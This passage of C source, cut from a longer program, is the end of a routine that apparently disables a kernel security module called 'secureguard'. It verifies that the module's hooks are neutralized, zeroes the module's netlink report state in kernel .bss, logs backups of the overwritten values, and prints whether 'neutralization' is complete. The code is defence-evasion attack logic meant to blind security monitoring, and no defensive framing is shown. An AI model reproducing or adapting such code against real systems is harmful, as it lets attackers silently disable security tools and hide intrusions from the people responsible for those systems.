             n_structs, SG_EXPECTED_MIN_STRUCTS, failed_chunks, zeroed, expect,
             hooks_ok);
  fsync(STDERR_FILENO);

  /* 4. Zero the netlink report state (.bss) ONLY AFTER hooks verified clean. */
  int report_ok = 0;
  if (hooks_ok) {
    report_ok = sg_zero_report_state(fd, &r);
  } else {
    pr_warning("sg: hooks NOT verified clean — skipping .bss report-state "
               "writes entirely\n");
    fsync(STDERR_FILENO);
  }

  int n_bss_backups = 0;
  for (int i = 0; i < sg_backup_count; i++) {
    if (sg_backup[i].is_bss) {
      n_bss_backups++;
    }
  }
  pr_warning("sg: original-value backups summary: total=%d (handler=%d bss=%d "
             "dropped=%d) saved at %s (mode 0644, also in static sg_backup[])\n",
             sg_backup_count, sg_backup_count - n_bss_backups, n_bss_backups,
             sg_backup_dropped, SG_BACKUP_PATH);
  fsync(STDERR_FILENO);

  int ok = hooks_ok && report_ok;
  if (!ok) {
    pr_warning("sg: NEUTRALIZATION INCOMPLETE — hooks_ok=%d report_ok=%d "
               "n_structs=%d failed_chunks=%d zeroed=%d (expect >=%d); some "
               "secureguard hooks may remain ACTIVE\n",
               hooks_ok, report_ok, n_structs, failed_chunks, zeroed, expect);
    fsync(STDERR_FILENO);
    return 0;
  }
  pr_success("sg: neutralization complete — n_structs=%d failed_chunks=0 "
             "zeroed=%d (>=%d) and report state zeroed\n",
             n_structs, zeroed, expect);
  fsync(STDERR_FILENO);
  return 1;
}
